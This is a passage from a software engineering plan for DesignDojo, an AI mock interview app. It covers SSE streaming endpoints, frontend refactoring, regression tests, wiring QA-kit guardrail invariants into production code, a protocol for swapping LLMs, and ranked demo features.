  - `GET /interview/{session_id}/turns/{run_id}/events` → returns `StreamingResponse` enforcing all strict WHATWG §9.2 headers (`Content-Type: text/event-stream; charset=utf-8`, `Cache-Control: no-cache, no-store, no-transform`, `X-Accel-Buffering: no`), `Accept` validation, `Last-Event-ID` replay, `retry: 3000`, `15s` `: keepalive` heartbeats, `204 No Content` after expiry/post-close reconnect, and `404` on unknown `run_id`.
  - Keep existing `POST /interview/turn` (`await service.asubmit_turn(payload)`) 100% backward-compatible for tests, CLI, MCP, and evals.

### Phase 5 — Frontend Refactor to Native `EventSource`, State Machine & A11y Fixes (Fixes C-05, H-02, H-04)
- Upgrade `next` (`14.2.3` → patched `14.2.x`), remove unused `clsx`/`tailwind-merge`/`utils.ts`, add `.eslintrc.json`.
- Decompose `frontend/src/app/page.tsx` (`867` lines, `35` `useState`) into:
  - `frontend/src/hooks/useInterviewSession.ts` (`useReducer` state machine: `lobby | starting | idle | streaming | error`):
    - Stores `pendingClientTurnId` per attempt so **Retry reuses the exact same `client_turn_id`**.
    - Calls `POST /interview/{sid}/turns` → opens `new EventSource(apiUrl(stream_url))` → handles `phase`, `jev_verified`, `routed`, `token`, `done`, `error` events → calls `es.close()` on `done` / Restart / Lobby / unmount!
    - Replaces fake `elapsedSeconds >= 5` `"Verifying decision gate..."` copy with **real live SSE phase messages**.
  - `frontend/src/hooks/useTraces.ts` (eliminates the `selectedTraceId` refetch loop!).
  - `frontend/src/hooks/useProviderConfig.ts`.
- Fix accessibility across all modals/drawers (`role="dialog"`, `aria-modal="true"`, `aria-live="polite"`, `aria-label` on icon buttons, `>= 44px` hit targets or padded touch areas, WCAG AA contrast `>= 4.5:1`).

### Phase 6 — Strict Verification & Regression Test Suite
1. **Event-Loop Non-Blocking Test:** Start a simulated `2.5s` async OpenJev `/decide` call via `POST /interview/{sid}/turns` and verify `GET /health` responds concurrently in `< 50 ms`.
2. **WHATWG SSE Header & Protocol Unit Tests (`backend/tests/test_sse_stream.py`):**
   - Assert exact headers: `content-type == "text/event-stream; charset=utf-8"`, `cache-control == "no-cache, no-store, no-transform"`, `x-accel-buffering == "no"`.
   - Assert wire format (`retry: 3000\n\n`, monotonic `id:`, `event:`, single-line JSON `data:`, `\n\n` framing).
   - Assert `Last-Event-ID: 2` replays strictly events `id > 2` without re-invoking the LLM.
   - Assert reconnecting after expiry returns `204 No Content` (empty body) and unknown `run_id` returns `404`.
   - Assert `Accept: application/xml` returns `406 Not Acceptable`.
3. **Concurrency & Idempotency Tests:** Two simultaneous `POST /interview/{sid}/turns` with identical `client_turn_id` return the same `run_id` and execute the graph **exactly once**; two simultaneous requests with *different* `client_turn_id` serialize cleanly under the per-session `asyncio.Lock` (zero double-execution race!).
4. **Trace Waterfall Verification:** Assert `openjev.decide` and `{speaker}.render` spans have real non-zero durations (`> 0 ms`) and dot-namespaced `jev.*` attributes.
5. **CI & Eval Hygiene:** Update `ci.yml` (add `npx tsc --noEmit`, `npm run lint`, `npm audit --audit-level=high`, fix suite label counts `22`/`10`), fix multi-turn `jev_invoked_cases` in `run_evals.py`, and re-run multi-seed (`runs_per_case=3`) live benchmarks to strengthen statistical significance (`p < 0.05`).

---

## 4. Implementation note (as built)

- SSE framing kept: `retry: 3000`, single-line JSON `data:`, `\n\n` boundaries, 15 s `: keepalive`.
- The client is `fetch` + `response.body.getReader()` with a hand-written parser, **not** native
  `EventSource`, because the turn carries a JSON body and auth headers that `EventSource` cannot send.
- Streaming is a direct `POST /interview/{session_id}/turns/stream`; the 202 + `GET .../events`
  handshake was not built. The legacy `POST /interview/turn` is unchanged.
- `token` deltas are post-guard chunks of the final `response_text`, since the LLM client is
  non-streaming; no unguarded text can reach the browser.
- `Accept`/406 validation, `Last-Event-ID` replay, and the `204`/`404` expiry responses are not
  implemented: they belong to the 202+GET handshake that was intentionally not built.
- Stop aborts the client stream only; the server completes the turn atomically so the checkpoint
  stays valid.
- `page.tsx` hook decomposition (Phase 5) is deferred.
- Time-to-first-**token** < 2 s is not met by construction (post-guard chunking); first *visible
  feedback* (`agent_status`) is emitted immediately.
- Cloudflare no-buffering and the recorded demo remain manual verification steps.

# PART III — Model-Independent QA Kit Wiring, Model-Swap Protocol & Competition Demo Roadmap

## 1. Wiring the 6 QA-Kit Layers Into DesignDojo's *Real* Production Classes

> **Strict Anti-Duplication Rule:** Do **not** drop the 6 standalone QA-Kit scripts alongside production code as disconnected parallel modules (testing toy classes while FastAPI runs different classes creates false confidence). Wire every invariant directly into DesignDojo's existing production modules and assert them in `pytest` (`backend/tests/test_qa_invariants.py`).

| QA-Kit Layer | Real DesignDojo Production Target | Already Implemented | Exact Gap to Wire In |
| :--- | :--- | :--- | :--- |
| **`output_guard`** | `backend/src/designdojo/graph/output_guard.py` + `constants/guardrails.py` | C9 praise/score ban, DEV-008 guess patterns, word cap, C2 floor-return, `answer_from_bank` missing-metric check, `deny_out_of_bank` invented-spec check | **Add:** (1) `EXTERNAL_SOURCE` regex ban (`Hello Interview`, `Alex Xu`, `Wikipedia`, `according to`, `in the real world`, `Bitly uses`); (2) universal C1 unbacked-number check across all `panel_to_candidate` turns against `frozen_session_config + candidate_last_turn`; (3) verify `guard_canned_line()` passes `OutputGuard.check()` by construction. |
| **`gate_engine`** | `backend/src/designdojo/tools/moderator_tools.py` + `graph/workflow.py` (`stageExitSnapshots`) | Snapshot-freeze on transition (`workflow.py:293`), stall forced transition (`moderator.py:533`), substantive whiteboard & requirement counts | **Add:** Provenance-anchored requirement tracking (`provenance: "brief:*" | "candidate_basis" | None`) so **only provenance-attached requirements** advance C6 exit counters (anti-threshold-riding), plus deterministic gate-trace event list for X-Ray inspection. |
| **`scorecard`** | `backend/src/designdojo/tools/hiring_tools.py` | Code-computed composite score, belt mapping, verbatim quote verification | **Add:** Explicit invariants pinned in tests: `sum(WEIGHTS) == 100`, zero-state safety (`total == 0` / White Belt), non-mutation of input `InterviewState`, identical SHA-256 hash on repeated runs, idempotent per-pair collision reconciliation, and turn-order signal (`asked_scale_before_storage_design`). |
| **`detectors`** | `backend/src/designdojo/graph/workers/fact_checker.py`, `extractor.py`, `constants/guardrails.py` | Bare-number scale/magnitude detection, prompt-injection patterns, dedup & consistency collision checks | **Add:** Sentence-boundary splitting (`(?<=[.!?])\s+` so `99.9%` never splits), explicit `BASIS_MARKERS` check on bare numbers, Jaccard token-overlap (`threshold=0.45`) for paraphrased duplicate REQs, and explicit 3-state collision lifecycle (`pending` → `armed` → `resolved`). |
| **`config_resolution`** | `backend/src/designdojo/loaders/session_sampler.py` + `scripts/validate_bank_entry.py` + `data/problems/*.json` | Deterministic session sampling, `belt_range` validation, `test_bank_quality_gates.py` (white-belt 100K vs 100M fixed) | **Fix & Add:** (1) Remove the live **`US-East` region presumption** from `data/problems/url-shortener.json`; (2) wire `find_source_conflicts()`, `find_question_presumptions()`, and `difficulty_monotonic()` into `validate_bank_entry.py` & CI across **all 4** `data/problems/*.json` entries asserting `== []`. |
| **`qa_tests` (Replay)** | `backend/tests/test_qa_invariants.py` (new, wired into CI next to frozen evals) | 178 unit tests + 49 mock evals | **Add Section 6 End-to-End Deterministic Replay Test:** Run a 7-turn scripted session through real `process_turn()` (`LLM_PROVIDER=mock`) twice → assert identical **SHA-256 hash** across full trace (skills, gates, guard verdicts, scorecard), zero in-flight guard violations, and distinct deterministic hash for an alternate script. |

### Three Bugs Caught in the External QA-Kit Snippets (Do Not Copy Blindly!)
1. **Wrong `BELT_ORDER` (`config_resolution.py:10`):** The pasted kit defines `["white", "yellow", "green", "brown", "black"]`. DesignDojo's canonical belt order (`constants/interview.py`, `MASTER.md`, all 4 problem JSONs) uses **`"blue"`**, not `"brown"`: `["white", "yellow", "green", "blue", "black"]`.
2. **Hardcoded Sandbox Path (`qa_tests.py:210`):** References `/home/z/my-project/scripts/url-shortener-entry.json`. Must iterate dynamically over `Path("data/problems").glob("*.json")` in our repo.
3. **Standalone Toy Logic:** `qa_tests.py` Section 6 builds a synthetic `run_session()` loop instead of calling `designdojo.graph.builder.process_turn()`. Our real replay test MUST execute **`process_turn()`** directly so the SHA-256 proof verifies production code, not a test stub.

---

## 2. Strict Model-Swap Protocol (Applies to Qwen 3.5 ~8 GB or Any LLM Change)

Whenever swapping the generative LLM (e.g., `gemma-4-26b` ↔ `qwen3.5-9b` ~8 GB ↔ cloud API):

1. **Model-Independent Core Must Stay 100% Green First:** Run `pytest backend/tests` + `test_qa_invariants.py` (SHA-256 replay hash). A model swap changes **none** of these 5 deterministic code layers—that is the proof that DesignDojo does not rely on raw LLM capacity for correctness.
2. **Never Relax `OutputGuard` for a "Smarter" Model:** Fluency ≠ compliance. Stronger models produce *more fluent* `DEV-008` guess solicitations and C1 external-source fabrications; `OutputGuard` enforces patterns regardless of model quality.
3. **Strip `<think>...</think>` Blocks for Reasoning Models (e.g., Qwen 3.5):** Add a pre-parse/pre-guard `<think>` stripper (or pass `enable_thinking=False`) in `llm/client.py` so hidden reasoning tokens never break Slot-3 JSON or trip `OutputGuard`'s 120-word cap.
4. **Invalidate & Re-Run All 17 Frozen Cases (`evals/evals.yaml`):** Frozen pass rates earned on `gemma-4-26b` are **invalidated** by a model swap. Sequence:
   - `QA Kit green (model-independent)` → `re-run 17 frozen + 22 dev + 10 held-out cases on the new model (runs_per_case >= 3)` → `add 3–5 OpenJev-exercising boundary cases to held_out` → `re-freeze any legitimate transcript updates explicitly as case-v2`.
5. **Add Missing Frozen Case (Assumption Registration Chain):** Add a dedicated multi-turn case pinning: *candidate asks out-of-bank question → Analyst denies without guessing (`DEV-008`) → candidate states assumption + basis → assumption registered with provenance in state → later Architect/Skeptic probe conditions directly on that registered assumption*.

---

## 3. Competition Demo Features (Ranked by Judge Impact vs. Engineering Cost)

Prioritized specifically to showcase **model-independence, deterministic guardrails, and live OpenJev verification** on stage:

| Rank | Feature | Judge Thesis Demonstrated | Clean Integration Path in Current Stack |
| :---: | :--- | :--- | :--- |
| **1** | **X-Ray Mode (Live Decision Inspector)** | *"No other LLM demo can show its real-time decision trace; we can."* | Toggleable pill in Arena header subscribing to Part II's SSE events (`phase`, `detector`, `skill`, `jev_verified`, `gate`, `guard`). Zero extra backend compute—just renders live telemetry already emitted by the fixed per-node spans! |
| **2** | **Adversarial Gauntlet ("Break the Panel")** | *"Our constraints ARE the product."* | Optional Lobby mode / preset drawer letting judges fire 1-click attacks (prompt injection, rubric-fishing, gaslighting, REQ threshold-riding) and watch `OutputGuard` + OpenJev reject every attempt live with calibrated probabilities. |
| **3** | **Live Deterministic Replay Hash** | *"`Code decides, LLM renders` as a verifiable SHA-256 hash on a slide."* | CLI / UI button executing `test_qa_invariants.py` Section 6 twice back-to-back and displaying identical SHA-256 hashes side by side. |
| **4** | **Belt Dial (Config Diff Preview)** | *"The brief is the surface; the frozen config is the depth."* | Toggle inside Lobby / X-Ray showing the same problem brief (`url-shortener`) resolved at **White Belt** (`100K/mo`) vs. **Green Belt** (`100M/mo`) side by side from `SessionSampler`. |
| **5** | **Audit-Linked Scorecard** | *"Zero uncalibrated scores—every point links to a verbatim receipt."* | Make every `Turn N` badge inside `ScorecardModal.tsx` scroll & briefly highlight that exact candidate message in the Arena stream. |
| **6** | **Judges vs. C9 & Guard Telemetry Dashboard** *(Stretch)* | Calibrated human-vs-code scoring agreement + guard deny-rate per dimension. | Built on top of existing `LocalTraceStore` `/api/traces/stats` + `docs/evals/CALIBRATION.md`. |

